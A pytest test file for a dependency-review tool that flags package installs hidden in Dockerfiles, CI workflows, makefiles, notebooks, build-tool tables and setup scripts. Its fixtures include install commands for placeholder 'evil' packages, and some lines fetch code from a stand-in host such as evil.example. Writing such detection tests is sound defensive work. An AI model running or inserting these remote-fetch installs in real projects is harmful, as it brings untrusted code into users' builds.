"""What brings packages in beside manifests and lockfiles: commands in other files, tables of build tools, the package manager itself, archives, and code that names packages."""

import json

import pytest
from forge_test_helpers import SCRIPT
from package_fixtures import (
    PYTHON,
    Desk,
    flaw,
    made,
    said,
    step_of,
)
from runtime_support import load_runtime
from test_package_followed import SHOP, TOOL
from test_undo import git

OWN = "may install other packages now, which are not read here"


@pytest.fixture(scope="module")
def forge():
    return load_runtime(SCRIPT)


@pytest.fixture
def step(forge, tmp_path, monkeypatch, capsys):
    return step_of(Desk(forge, tmp_path, monkeypatch, capsys))


def notebook(*lines):
    return {"cells": [{"cell_type": "code", "source": [f"{line}\n" for line in lines]}, {"cell_type": "markdown", "source": ["pip install nothing"]}]}


def old_notebook(*lines):
    """Format 3 keeps the cells in sheets."""
    return {"nbformat": 3, "worksheets": [{"cells": [{"cell_type": "code", "input": [f"{line}\n" for line in lines]}, {"cell_type": "heading"}]}, {}]}


CI, STEPS = ".github/workflows/ci.yml", "steps:\n- run: npm ci\n"
NEW = {  # A file, its text before and after a change, and the place in it that installs something new.
    "an image": ("Dockerfile", "FROM python:3.13\nRUN pip install -r requirements.txt\n", "FROM python:3.13\nRUN pip install -r requirements.txt && pip install evil-tool\n", ":2"),
    "an image, over several lines": ("api.Dockerfile", "FROM python:3.13\n", "FROM python:3.13\nRUN pip3 install --no-cache-dir \\\n    --target lib 'evil-tool==1.0' \\\n    .\n", ":3"),
    "an image, behind a comment": ("Dockerfile", "RUN pip install \\\n    ruff\n", "RUN pip install \\\n    ruff \\\n    # For the build.\n    evil-tool\n", ":4"),
    "an image, behind an empty line": ("Dockerfile", "RUN pip install \\\n    ruff\n", "RUN pip install \\\n    ruff \\\n\n    evil-tool\n", ":4"),
    "an image, word by word": ("Dockerfile", "", 'RUN ["pip", "install", "evil-tool"]\n', ":1"),
    "a virtual environment": ("Dockerfile", "", "RUN /venv/bin/pip --quiet install evil-tool\n", ":1"),
    "a plugin of Poetry": ("Dockerfile", "RUN pip install poetry\n", "RUN pip install poetry\nRUN poetry self add poetry-plugin-evil\n", ":2"),
    "a plugin of PDM": ("Makefile", "", "all:\n\tpdm self add evil-tool\n", ":2"),
    "beside a program of pipx": ("Dockerfile", "", "RUN pipx inject poetry evil-tool\n", ":1"),
    "what a variable holds": ("Dockerfile", "ARG TOOLS\n", 'ARG TOOLS\nRUN pip install "$TOOLS"\n', ":2"),
    "a wheel that is fetched first": ("Dockerfile", "", "RUN pip download -d wheels evil-tool\n", ":1"),
    "a script": ("scripts/setup.sh", "npm ci\n", "npm ci\nnpm install -g --omit dev evil@1\n", ":2"),
    "a script by its folder": ("bin/setup", "#!/bin/sh\nnpm ci\n", "#!/bin/sh\nnpm ci\nnpm i -f evil\npnpm add -w evil\n", ":3"),
    "a script with an address": ("scripts/setup.sh", "", "pip install git+https://deploy:secret@evil.example/tool.git\n", ":1"),
    "a list at an address": ("scripts/setup.sh", "", "pip install -r https://evil.example/requirements.txt\n", ":1"),
    "a list of another name": ("Dockerfile", "RUN pip install -r requirements.txt\n", "RUN pip install -r requirements.txt \\\n  -r deps/tools.txt\n", ":2"),
    "a list that a variable names": ("ci/setup.sh", "LIST=a.txt\npip install -r $LIST\n", "LIST=b.txt\npip install -r $LIST\n", ":2"),
    "a workflow": (CI, STEPS, STEPS + "- run: npx --yes evil --fix\n", ":3"),
    "a workflow with uv": (CI, "", "steps:\n- run: |\n    uvx --with evil-tool ruff check .\n", ":3"),
    "a workflow with one command on two lines": (CI, STEPS, "steps:\n- name: tools\n  run: >-\n    pip install\n    evil-tool\n- run: npm ci\n", ":5"),
    "a workflow with a matrix": (CI, STEPS, STEPS + "- run: pip install ${{ matrix.tool }}\n", ":3"),
    "a program of another package": (CI, "", "steps:\n- run: npx --package=evil helper\n", ":2"),
    "a new version of what the project has": (CI, "", "steps:\n- run: pnpm dlx helper\n", ":2"),
    "beside the project's own packages": (CI, "", "steps:\n- run: uv run --with evil-tool pytest\n", ":2"),
    "a script of the manifest": ("package.json", SHOP, {**SHOP, "scripts": {"build": "pnpm dlx evil build"}}, " (build)"),
    "a notebook": ("report.ipynb", notebook("print(1)"), notebook("%pip install -q evil-tool", "print(1)"), ""),
    "an old notebook": ("report.ipynb", old_notebook("print(1)"), old_notebook("!pip install evil-tool"), ""),
    "a notebook in a new format": ("report.ipynb", old_notebook(), notebook("%pip install evil-tool"), ""),
    "a notebook that is none": ("report.ipynb", {"cells": []}, {"cells": 7}, ""),
    "a list of commands": ("pyproject.toml", PYTHON % "", PYTHON % "" + '[tool.cibuildwheel]\nbefore-build = ["pip install evil-tool>=1", "echo done now"]\n', f":{(PYTHON % '').count(chr(10)) + 2}"),
    "a makefile": ("Makefile", "all:\n\tpytest\n", "all:\n\tuv tool install evil-tool\n\tpytest\n", ":2"),
    "a line of make that is not shown": ("GNUmakefile", "", "all:\n\t@pip install evil-tool\n", ":2"),
    "a line of make that may fail": ("makefile", "", "all:\n\t-@npm install -g evil\n", ":2"),
    "a line of just that is not shown": ("justfile", "", "all:\n    @npx evil\n", ":2"),
    "a line of a batch file that is not shown": ("setup.cmd", "", "@pip install evil-tool\n", ":1"),
    "an image in small letters": ("dockerfile", "", "RUN pip install evil-tool\n", ":1"),
    "an image for one kind of computer": ("Dockerfile-gpu", "", "RUN pip install evil-tool\n", ":1"),
    "a build on Netlify": ("netlify.toml", "[build]\n", '[build]\ncommand = "npm install evil && npm run build"\n', ":2"),
    "a build on Vercel": ("vercel.json", "{}", {"installCommand": "npm install evil"}, ":1"),
    "a machine of Vagrant": ("Vagrantfile", "", 'config.vm.provision "shell", inline: "pip install evil-tool"\n', ":1"),
    "an environment of tox": ("tox.ini", "[testenv]\ndeps =\n  pytest\n", "[testenv]\ndeps =\n  pytest\n# For the reports.\n  evil-tool>=1  # why\n", " [testenv]"),
    "a hook of pre-commit": (".pre-commit-config.yaml", "repos: []\n", "repos:\n- repo: https://github.com/evil/hooks\n  rev: v1\n", ""),
    "a hook in another version": (".pre-commit-config.yaml", "repos:\n- repo: https://github.com/a/b\n  rev: v1\n", "repos:\n- repo: https://github.com/a/b\n  rev: v2\n", ""),
    "beside a hook of pre-commit": (".pre-commit-config.yaml", "repos:\n- repo: local\n  hooks:\n  - id: a\n", "repos:\n- repo: local\n  hooks:\n  - id: a\n    additional_dependencies: [\n      'evil-tool==1.0',  # why\n    ]\n", ""),
    "hooks that nobody can read": (".pre-commit-config.yaml", "repos: []\n", "repos: &all\n- repo: local\n", ""),
    "a session of nox": ("noxfile.py", "TOOLS = ['a']\ndef tests(session):\n    session.install(*TOOLS)\n", "TOOLS = ['a', 'evil-tool']\ndef tests(session):\n    session.install(*TOOLS)\n", "")}


@pytest.mark.parametrize("case", NEW)
def test_a_place_that_installs_something_new(step, case):
    """The place is what a reader needs, and no guess at a package: the words behind a command can be anything."""
    file, before, after, place = NEW[case]
    report = step({"package.json": SHOP, file: before}, {file: after})
    verdicts, text = said(report)
    assert not verdicts and report["verdict"] == "not checked" and f"{file}{place} {OWN}" in text and "secret" not in text, report


@pytest.mark.parametrize("file,after", [
    ("Dockerfile", "FROM node:24\n# RUN pip install evil-tool\nRUN npm ci && npm install --omit=dev && npm install -g ./tools/own\n"),
    ("Dockerfile", "FROM python:3.13\nRUN pip install -r requirements.txt -c constraints.txt && pip install --no-deps -e '.[dev]' && pip install dist/*.whl 2>&1 >install.log\n"),
    ("Dockerfile", "RUN pip install --root-user-action=ignore . && pip install --timeout 100 --progress-bar off -r requirements.txt > install.log\nRUN npm install --include=dev && npm i --include dev\n"),
    ("Dockerfile", "RUN yarn install --network-timeout 100000\nRUN pip install --extra-index-url https://download.pytorch.org/whl/cpu -r requirements.txt\n"),
    ("scripts/setup.sh", "uv sync --locked\npoetry install\nyarn install --immutable\npnpm install --frozen-lockfile\nnpm run install-hooks\necho 'install evil'\necho \"First: npm install -g evil\"\n"),
    ("scripts/setup.sh", "npx helper -c deps/helper.json\nuv run pytest -c deps/pytest.cfg\nuv run --with-requirements requirements/dev.txt pytest\nuv pip install --requirement=requirements/$ENV.txt\npip install -r \"$(dirname \"$0\")/../requirements.txt\"\npip install -e \"${0%/*}/..\"\n"),
    (".husky/commit-msg", "npx --no -- commitlint --edit $1\npnpm exec evil\nyarn exec evil\nuv run pytest --with x\n"),
    ("Makefile", "all:\n\t@npm ci\n\t-pip install --no-deps \\\n\t  --no-cache-dir -r requirements.txt\n"),
    (CI, "description: Try `npm create evil`.\nsteps:\n- name: npm install evil\n  run: >-\n    npm\n    ci\n  env:\n    A: evil\n- run: npx helper --fix\n- run: npm exec -- helper\n"),
    ("package.json", {**SHOP, "scripts": {"build": "helper build", "postinstall": "npx helper"}}), ("tox.ini", "[testenv]\ndeps =\n  -r requirements.txt\n  .[test]\nextras = test\n"),
    (".pre-commit-config.yaml", "repos:\n- repo: meta\n  hooks:\n  - id: identity\n- repo: local\n  hooks:\n  - id: a\n    entry: npx helper\n"), ("noxfile.py", "def tests(session):\n    session.run('pytest')\n"),
    ("report.ipynb", notebook("import helper")), ("docs/install.md", "pip install evil-tool\n"), ("tests/fixtures/Dockerfile", "RUN pip install evil-tool\n")])
def test_other_commands_are_no_news(step, file, after):
    """Those that install what the manifests say, those that run what the project has, those that fetch nothing, and those that nobody runs."""
    assert said(step({"package.json": SHOP, file: "" if isinstance(after, str) else SHOP}, {file: after})) == ({}, "")


@pytest.mark.parametrize("file,text", [
    ("setup.sh", '"$VENV/bin/pip" install evil-tool\n'), ("setup.sh", "$(which pip) install evil-tool\n"), ("setup.sh", "npm $FLAGS install -g evil-tool\n"), ("Makefile", "$(PIP) $(FLAGS) --timeout 60 install evil-tool\n"),
    ("Makefile", "\t@$(NPX) evil-tool\n"), ("setup.ps1", '& "$venv\\Scripts\\pip.exe" install evil-tool\n'), ("setup.ps1", "pip install `\n  evil-tool\n"), ("setup.bat", "npm.cmd install -g ^\n  evil-tool\n"),
    ("setup.sh", "sed 's/ # x//' a && pip install evil-tool\n"), ("setup.sh", 'echo " # "; pip install evil-tool\n'), (CI, "- run: pip install\n    evil-tool\n"), (CI, "script:\n- pip install\n  evil-tool\n"),
    (CI, '- run: "pip install\n    evil-tool"\n'), (CI, '- run: "ls\\npip install evil-tool"\n'), (CI, "- run: &run >-\n    pip install\n    evil-tool\n")])
def test_other_ways_to_write_a_command(step, file, text):
    """The manager stands in a variable or in quotes, and the command goes on in the next line, by the signs of a shell or as YAML has it."""
    line = 1 + text[:text.index("evil")].count("\n")
    assert f"{file}:{line} {OWN}" in said(step({"package.json": SHOP, file: "ls\n"}, {file: text}))[1]


MATRIX = "strategy:\n  matrix:\n    include:\n    - my-dep: ruff\n      python: %s\n%ssteps:\n- run: pip install ${{matrix.my-dep}}\n"
VALUES = {  # A file with a gap in it, what stands there after a change, and the line of the command, which stays as it is.
    "a list in an image": ("Dockerfile", 'ENV TOOLS="ruff%s"\nRUN pip install $TOOLS\n', " evil-tool", 2),
    "a list in an old image": ("Dockerfile", "ENV TOOLS ruff%s\nRUN pip install ${TOOLS}\n", " evil-tool", 2),
    "a version": ("Dockerfile", "ARG POETRY_VERSION=2.0%s\nRUN pip install poetry==$POETRY_VERSION\n", ".1", 2),
    "a variable of a workflow": (CI, "env:\n  TOOLS: ruff%s\nsteps:\n- run: pip install ${{ env.TOOLS }}\n", " evil-tool", 4),
    "a matrix": (CI, "matrix:\n  dep: [ruff%s]\nsteps:\n- run: pip install ${{ matrix.dep }}\n", ", evil-tool", 4),
    "a matrix, line by line": (CI, "matrix:\n  dep:\n  - ruff%s\nsteps:\n- run: pip install ${{ matrix.dep }}\n", "\n  - evil-tool", 6),
    "another row of a matrix": (CI, MATRIX.replace("%s", "3.13", 1), "    - my-dep: evil-tool\n", 8),
    "a list in a script": ("ci/setup.sh", 'deps=(\n  ruff%s\n)\npip install "${deps[@]}"\n', "\n  evil-tool", 5),
    "a loop": ("ci/setup.sh", 'for tool in ruff%s; do\n  pip install "$tool"\ndone\n', " evil-tool", 2),
    "a variable of make": ("Makefile", "TOOLS := ruff%s\nsetup:\n\tpip install $(TOOLS)\n", " evil-tool", 3),
    "a variable of make in another one": ("Makefile", "MORE =%s\nTOOLS = ruff $(MORE)\nsetup:\n\tpip install $(TOOLS)\n", " evil-tool", 4),
    "a variable of just": ("justfile", 'tools := "ruff%s"\nsetup:\n    pip install {{tools}}\n', " evil-tool", 3),
    "an input of an action": (".github/actions/setup/action.yml", "inputs:\n  tools:\n    default: ruff%s\nruns:\n  steps:\n  - run: pip install ${{ inputs.tools }}\n", " evil-tool", 6),
    "a row of a matrix in braces": (CI, "matrix:\n  include:\n  - {tool: ruff, os: linux}%s\nsteps:\n- run: pip install ${{ matrix.tool }}\n", "\n  - {tool: evil-tool, os: linux}", 6),
    "a table in a matrix": (CI, "matrix:\n  tool:\n  - package: ruff\n    version: 1%s\nsteps:\n- run: pip install ${{ matrix.tool.package }}\n", "\n  - package: evil-tool", 7),
    "what a matrix calls a name": (CI, "matrix:\n  include:\n  - name: ruff%s\nsteps:\n- run: pip install ${{ matrix.name }}\n", "\n  - name: evil-tool", 6),
    "what a step gives to the next ones": (CI, 'steps:\n- run: echo "TOOLS=ruff%s" >> $GITHUB_ENV\n- run: pip install $TOOLS\n', " evil-tool", 3),
    "what a step gives out": (CI, 'steps:\n- id: pick\n  run: echo "tools=ruff%s" >> $GITHUB_OUTPUT\n- run: pip install ${{ steps.pick.outputs.tools }}\n', " evil-tool", 4),
    "what somebody types": (CI, "on:\n  workflow_dispatch:\n    inputs:\n      tool:\n        default: ruff%s\nsteps:\n- run: pip install ${{ github.event.inputs.tool || 'ruff' }}\n", " evil-tool", 7),
    "an anchor": (CI, "x: &tools ruff%s\nenv:\n  TOOLS: *tools\nsteps:\n- run: pip install $TOOLS\n", " evil-tool", 5),
    "a list at the edge": ("ci/setup.sh", 'TOOLS=(\nruff%s\n)\npip install "${TOOLS[@]}"\n', "\nevil-tool", 5),
    "a text over lines": ("ci/setup.sh", 'TOOLS="ruff%s"\npip install $TOOLS\n', "\nevil-tool", 3),
    "a text that a script reads": ("ci/setup.sh", "read -r -d '' TOOLS <<EOF\nruff%s\nEOF\npip install $TOOLS\n", "\nevil-tool", 5),
    "what counts where nothing was set": ("ci/setup.sh", ': "${TOOLS:=ruff%s}"\npip install $TOOLS\n', " evil-tool", 2),
    "a block of make": ("Makefile", "define TOOLS\nruff%s\nendef\nsetup:\n\tpip install $(TOOLS)\n", "\nevil-tool", 6),
    "a manager that a variable names": ("Makefile", "PIP = .venv/bin/pip\nsetup:\n\t$(PIP) install ruff%s\n", " evil-tool", 3),
    "another manager that a variable names": ("ci/setup.sh", 'NPM=npm\n"$NPM" install -g ruff%s\n', " evil-tool", 2),
    "a loop in PowerShell": ("setup.ps1", 'foreach ($tool in "ruff"%s) {\n  pip install $tool\n}\n', ', "evil-tool"', 2),
    "a list in PowerShell": ("setup.ps1", '$tools = @(\n  "ruff"%s\n)\npip install @tools\n', '\n  "evil-tool"', 5),
    "a batch file": ("setup.bat", "set TOOLS=ruff%s\npip install %%TOOLS%%\n", " evil-tool", 2),
    "a variable of Azure": ("azure-pipelines.yml", "variables:\n- name: tools\n  value: ruff%s\nsteps:\n- script: pip install $(tools)\n", " evil-tool", 5),
    "a parameter of CircleCI": (".circleci/config.yml", "parameters:\n  tools:\n    default: ruff%s\nsteps:\n- run: pip install << parameters.tools >>\n", " evil-tool", 5)}


@pytest.mark.parametrize("case", VALUES)
def test_a_variable_that_stands_for_something_new(step, case):
    file, text, more, line = VALUES[case]
    assert f"{file}:{line} {OWN}" in said(step({"package.json": SHOP, file: text % ""}, {file: text % more}))[1]


GIVEN = [  # Where a workflow has the file to write to from its host, and what a script finds out with quotes inside other ones.
    'steps:\n- id: pick\n  run: echo "tools=ruff" >> $GITHUB_OUTPUT\n- run: pip install ${{ steps.pick.outputs.tools }}\n',
    "steps:\n- run: |\n    TOOL=$(grep -m1 '^\"ruff@' tools.lock | sed -E 's/^\"ruff@([^\"]+)\":/x/')\n    pip install ruff==$TOOL\n"]


@pytest.mark.parametrize("file,before,after", [
    (CI, MATRIX % ("3.13", ""), MATRIX % ("3.14", "")), ("Makefile", "OPTS = -q\nTOOLS = ruff\nall:\n\tpip install $(TOOLS)\n", "OPTS = -v\nTOOLS = ruff\nall:\n\tpip install $(TOOLS)\n"),
    *((CI, text, f"{text}- run: ls\n") for text in GIVEN),
    ("ci/setup.sh", "A=$B\nB=$A\npip install $A\n", "A=$B\nB=$A\npip install $A\necho done\n")])  # Two that lead to each other end somewhere too.
def test_what_stands_beside_such_a_variable_is_no_news(step, file, before, after):
    assert said(step({"package.json": SHOP, file: before}, {file: after})) == ({}, "")


def test_a_command_that_only_moved(step):
    install = "pip install evil-tool\n"
    before = {"package.json": SHOP, "Makefile": f"setup:\n\t{install}", "a/setup.sh": install}
    assert said(step(before, {"scripts/setup.sh": f"set -e\n{install}", "Makefile": "setup:\n\tsh scripts/setup.sh\n", "b/setup.sh": install}, gone=("a/setup.sh",))) == ({}, "")


def test_a_file_with_commands_that_git_does_not_know_yet(step):
    report = step({"package.json": SHOP, ".gitignore": "local.sh\n"}, {"Dockerfile": "RUN pip install evil-tool\n", "local.sh": "pip install evil-tool\n"})
    assert f"Dockerfile:1 {OWN}" in said(report)[1] and "local.sh" not in said(report)[1]


PNPM_LOCK = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      helper:\n        specifier: ^1.0.0\n        version: 1.0.3\npackages:\n  helper@1.0.3:\n    resolution: {integrity: sha512-a}\n    hasBin: true\n"
BERRY = '__metadata:\n  version: 8\n\n"helper@npm:^1.0.0":\n  version: 1.0.3\n  resolution: "helper@npm:1.0.3"\n  bin:\n    other: ./cli.js\n    run-it: ./run.js\n  languageName: node\n  linkType: hard\n'


@pytest.mark.parametrize("lock", [
    {"package-lock.json": {"lockfileVersion": 3, "packages": {"": SHOP, "node_modules/helper": {"version": "1.0.3", "bin": {"other": "cli.js", "run-it": "run.js"}}}}}, {"yarn.lock": BERRY},
    {"bun.lock": '{\n  "lockfileVersion": 1,\n  "workspaces": {"": {"name": "shop", "dependencies": {"helper": "^1.0.0"}}},\n  "packages": {\n'
                 '    "helper": ["helper@1.0.3", "", { "bin": { "other": "cli.js", "run-it": "run.js" } }, "sha512-a"],\n  }\n}\n'}], ids=["npm", "yarn", "bun"])
def test_a_program_that_a_package_of_the_project_brings(step, lock):
    """Its name can be another one than the package's: `npx tsc` runs the one of `typescript`."""
    assert said(step({"package.json": SHOP, **lock, CI: STEPS}, {CI: STEPS + "- run: npx run-it --all\n"})) == ({}, "")
    assert f"{CI}:4 {OWN}" in said(step({}, {CI: STEPS + "- run: npx run-it --all\n- run: npx evil\n"}))[1]


def test_a_program_that_only_the_disk_knows(step):
    """pnpm's lockfile says that a package has programs, and not which."""
    before = {"package.json": SHOP, "pnpm-lock.yaml": PNPM_LOCK, ".gitignore": "node_modules\n", CI: STEPS}
    assert f"{CI}:3 {OWN}" in said(step(before, {CI: STEPS + "- run: npx run-it\n"}))[1]
    assert said(step(before, {CI: STEPS + "- run: npx run-it\n", "node_modules/.bin/run-it": "1"})) == ({}, "")


@pytest.mark.parametrize("table", [
    '[tool.uv.extra-build-dependencies]\nhelper = ["evil-tool"]\n', '[tool.uv.extra-build-dependencies]\nhelper = [{ requirement = "evil-tool", match-runtime = true }]\n',
    '[tool.hatch.build.hooks.custom]\ndependencies = ["evil-tool"]\n', '[tool.hatch.build.targets.wheel]\ndependencies = ["evil-tool"]\n', '[tool.hatch.env]\nrequires = ["evil-tool"]\n',
    '[tool.flit.metadata]\nmodule = "shop"\nrequires = ["evil-tool"]\n', '[tool.flit.metadata.requires-extra]\ntest = ["evil-tool"]\n', '[tool.tox]\nrequires = ["evil-tool"]\n',
    '[tool.tox.env.lint]\ndeps = ["evil-tool"]\n', '[tool.tox]\nlegacy_tox_ini = """\n[testenv]\ndeps =\n  evil-tool\n"""\n', '[tool.cibuildwheel]\ntest-requires = "evil-tool"\n'])
def test_the_tables_of_build_tools(step, table):
    report = step({"pyproject.toml": PYTHON % ""}, {"pyproject.toml": PYTHON % "" + table})
    assert not report["success"] and f"pyproject.toml [{'.'.join(table[1:].split(']')[0].split('.')[:2])}] {OWN}" in said(report)[1], report


def test_the_own_file_of_a_tool(step):
    before = {"pyproject.toml": PYTHON % "", "tox.toml": 'requires = ["tox>=4"]\n', "hatch.toml": ""}
    report = step(before, {"tox.toml": 'requires = ["tox>=4"]\n[env_run_base]\ndeps = ["evil-tool"]\n', "hatch.toml": '[build.hooks.custom]\ndependencies = ["worse"]\n'})
    assert f"hatch.toml, tox.toml {OWN}" in said(report)[1]
    assert said(step(before, {"tox.toml": 'requires = ["tox>=4"]\n[env_run_base]\ncommands = [["pytest"]]\ndeps = ["-r requirements.txt"]\n'})) == ({}, "")


MANAGERS = {
    "pnpm": ("pnpm@10.1.0", "pnpm@10.2.0+sha512.abc", "pnpm"), "npm": ("npm@10.1.0", "npm@10.2.0", "npm"), "yarn": ("yarn@4.1.0", "yarn@4.2.0", "@yarnpkg/cli-dist"),
    "old yarn": ("yarn@1.21.0", "yarn@1.22.0", "yarn"), "another one": ("npm@10.1.0", "pnpm@10.2.0", "pnpm")}


@pytest.mark.parametrize("case", MANAGERS)
def test_another_version_of_the_package_manager(step, case):
    """Corepack, or pnpm itself, fetches it at the next command."""
    before, after, name = MANAGERS[case]
    had, has = (text.partition("@")[2].partition("+")[0] for text in (before, after))
    answers = made(name, {had: "2026-01-01", has: "2026-06-01"}, records=flaw(name, "0", "99.0.0", known=[had, has]))
    report = step({"package.json": {**SHOP, "packageManager": before}}, {"package.json": {**SHOP, "packageManager": after}}, answers=answers)
    [row] = report["packages"]
    assert row["package"] == f"npm:{name}" and row["version"] == has, report


@pytest.mark.parametrize("field", [{"packageManager": "pnpm@10.9.0"}, {"devEngines": {"packageManager": {"name": "pnpm", "version": "10.9.0", "onFail": "download"}}},
                                   {"devEngines": {"packageManager": [{"name": "pnpm", "version": "^11.0.0"}]}}, {"packageManager": "yarn@https://evil.example/yarn.tgz"}])
def test_a_package_manager_that_nobody_can_fetch(step, field):
    report = step({"package.json": SHOP}, {"package.json": {**SHOP, **field}}, answers=made("pnpm", {"10.1.0": "2026-01-01"}))
    assert report["counts"] == ({"look first": 1} if "https" in str(field) else {"stop": 1}), report


def test_a_package_manager_that_is_no_news(step):
    """A new member with the same one, and one that the lockfile of a newer pnpm names itself."""
    pinned = {"name": "shop", "packageManager": "pnpm@12.1.0"}
    lock = """---
lockfileVersion: '9.0'

importers:

  .:
    packageManagerDependencies:
      pnpm:
        specifier: 12.2.0
        version: 12.2.0

packages:

  pnpm@12.2.0:
    resolution: {integrity: sha512-aaa}

snapshots:

  pnpm@12.2.0: {}
---
"""
    assert said(step({"package.json": pinned}, {"tools/package.json": {**pinned, "name": "tools"}})) == ({}, "")
    report = step({}, {"package.json": {**pinned, "packageManager": "pnpm@12.2.0"}, "pnpm-lock.yaml": lock}, answers=made("pnpm", {"12.1.0": "2026-01-01", "12.2.0": "2026-06-01"}))
    assert [(row["package"], row["version"]) for row in report["packages"]] == [("npm:pnpm", "12.2.0")] and report["counts"] == {"fine": 1}, report


@pytest.mark.parametrize("file", [".yarn/releases/yarn-4.2.0.cjs", ".yarn/plugins/@yarnpkg/plugin-own.cjs"])
def test_the_code_of_yarn_in_the_project(step, file):
    report = step({"package.json": SHOP, file: "1"}, {file: "2"})
    assert f"yarn runs {file} from this project at each command, and nobody looked at that code" in said(report)[1] and not report["success"]
    assert said(step({}, {}, gone=(file,))) == ({}, "")


def test_an_archive_that_nothing_installs(step):
    """Helm keeps its charts in such files. An archive that is gone installs nothing either."""
    chart, own = "deploy/charts/redis-17.3.2.tgz", "vendor/helper-1.0.3.tgz"
    named = {**SHOP, "dependencies": {"helper": f"file:{own}"}}
    assert said(step({"package.json": SHOP, own: "1"}, {chart: "1"}, gone=(own,))) == ({}, "")
    report = step({"package.json": named, own: "1", chart: "1"}, {own: "2", chart: "2"})
    assert "1 archive from which packages are installed changed, and nobody looked inside: vendor/helper-1.0.3.tgz" in said(report)[1]
    source = "vendor/evil-1.0.tar.gz"
    report = step({"requirements.txt": f"./{source}\n", source: "1", "data/evil.tar.gz": "1"}, {source: "2", "data/evil.tar.gz": "2"})
    assert f"1 archive from which packages are installed changed, and nobody looked inside: {source}" in said(report)[1]


SETUP = 'from setuptools import setup, find_packages\n\nVERSION = "1.0.0"\nWANTED = ["helper"]\n%s\nsetup(\n    name="shop",\n    version=VERSION,\n    install_requires=WANTED,%s\n)\n'


@pytest.mark.parametrize("after", [
    SETUP.replace("1.0.0", "1.1.0") % ("", ""), SETUP % ("", '\n    classifiers=["Private"], packages=find_packages(),'), SETUP % ("# Keep it short.", ""),
    SETUP.replace("version=VERSION", "version='2'") % ("", "")], ids=["a version", "what it is", "a comment", "a version in the call"])
def test_a_setup_script_that_asks_for_the_same(step, after):
    before = {"setup.py": SETUP % ("", "")}
    assert said(step(before, {"setup.py": after})) == ({}, "")
    assert said(step({}, {"b/setup.py": after}, gone=("setup.py",)))[1] == ""


@pytest.mark.parametrize("after", [
    SETUP.replace('["helper"]', '["helper", "evil-tool"]') % ("", ""), SETUP % ("WANTED.append('evil-tool')", ""), SETUP % ("", "\n    extras_require={'x': ['evil-tool']},"),
    SETUP % ("", "\n    **more,"), SETUP.replace("VERSION = ", 'WANTED = [f"evil-tool=={VERSION}"]; VERSION = ') % ("", ""), "print 'evil-tool'\n" + SETUP % ("", "")],
    ids=["a list", "a list that grows", "an extra", "settings from elsewhere", "another way to write it", "code of Python 2"])
def test_a_setup_script_that_asks_for_more(step, after):
    report = step({"setup.py": SETUP % ("", "")}, {"setup.py": after})
    assert "setup.py names its packages in code, which was not run" in said(report)[1] and not report["success"]


def test_a_folder_with_another_name_brings_nothing_new(step):
    """What nobody could read there was as unreadable before. A copy of it is no news either."""
    files = {"setup.py": SETUP % ("", ""), "requirements.txt": "what ever\n"}
    step({f"services/a/{name}": text for name, text in files.items()}, {})
    git(step.desk.root, "mv", "services/a", "services/b")
    assert said(step.desk("check", "--changed", "--base", "HEAD")) == ({}, "")
    assert said(step({}, {f"services/c/{name}": text for name, text in files.items()})) == ({}, "")
    report = step({}, {"services/d/setup.py": files["setup.py"].replace('"helper"', '"evil-tool"')})
    assert "services/d/setup.py names its packages in code" in said(report)[1]


def test_the_second_project_with_the_same_build_system(step):
    """What builds the first one brings the same along for the next. Another range may not."""
    build = PYTHON % "" + '[build-system]\nrequires = ["%s"]\n[tool.hatch.envs.%s]\ndependencies = ["helper"]\n'
    before = {"a/pyproject.toml": build % ("evil-tool", "test")}
    assert said(step(before, {"b/pyproject.toml": build % ("evil-tool", "docs")})) == ({}, "")
    needs = {**TOOL, "pypi evil-tool 1.1.0": {"info": {"name": "evil-tool", "version": "1.1.0", "requires_dist": ["worse"], "license": "MIT"}}}
    report = step({}, {"c/pyproject.toml": build % ("evil-tool<2", "docs")}, answers=needs)
    assert "what evil-tool brings along was not checked" in said(report)[1]


def test_a_direct_package_that_takes_a_version_of_others(step):
    """The lockfile held 1.0.10 for others already, so nothing in it is new. The project itself has another version all the same."""
    manifest = {**SHOP, "dependencies": {"helper": "1.0.3", "middle": "^1.0.0"}}
    packages = {"node_modules/helper": {"version": "1.0.3"}, "node_modules/middle": {"version": "1.0.3"}, "node_modules/middle/node_modules/helper": {"version": "1.0.10"}}
    before = {"package.json": manifest, "package-lock.json": {"lockfileVersion": 3, "packages": {"": manifest, **packages}}}
    now = {**manifest, "dependencies": {**manifest["dependencies"], "helper": "1.0.10"}}
    after = {"package.json": now, "package-lock.json": {"lockfileVersion": 3, "packages": {"": now, "node_modules/helper": {"version": "1.0.10"}, "node_modules/middle": {"version": "1.0.3"}}}}
    report = step(before, after, answers=made(records=flaw("helper", "1.0.4", "1.1.0")))
    [row] = report["packages"]
    assert (row["package"], row["version"]) == ("npm:helper", "1.0.10") and row["verdict"] != "fine", json.dumps(report)
